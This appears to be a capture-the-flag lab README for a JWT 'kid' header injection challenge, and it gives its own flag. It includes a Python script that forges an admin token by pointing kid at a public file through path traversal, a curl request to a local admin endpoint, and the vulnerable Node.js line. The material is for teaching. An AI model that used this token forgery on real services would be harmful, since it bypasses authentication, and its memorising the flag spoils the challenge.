# JWT "kid" Header Injection — Medium

**Category:** 07-api
**Flag:** `FLAG{jwt_kid_medium_ok}`

## Objective

An unknown `kid` is genuinely rejected now — keys are loaded from
files on disk instead. `kid` becomes part of a file path with no
sanitization.

## Run

```bash
./run.sh   # port 15602
```

## Forging a Token

```python
import json, base64, hmac, hashlib, urllib.request

def b64url(data):
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

def forge(payload, secret, kid):
    header = {"alg": "HS256", "typ": "JWT", "kid": kid}
    h = b64url(json.dumps(header).encode())
    p = b64url(json.dumps(payload).encode())
    sig = hmac.new(secret.encode(), (h + '.' + p).encode(), hashlib.sha256).digest()
    return f"{h}.{p}.{b64url(sig)}"

secret = urllib.request.urlopen("http://localhost:15602/public-readme.txt").read().decode()
token = forge({"username": "attacker", "role": "admin"}, secret, "../public-readme.txt")
print(token)
```

```bash
curl -s http://localhost:15602/api/admin -H "Authorization: Bearer <forged token>"
```

## The Bug

```js
key = fs.readFileSync(path.join(KEYS_DIR, header.kid), 'utf8');   // 🚨 no path sanitization
```

`kid = "../public-readme.txt"` escapes the `keys/` directory entirely
and reads an ordinary public file instead. Because that file's exact
bytes are something anyone can fetch themselves, it works perfectly
well as an HMAC key an attacker can also reproduce.
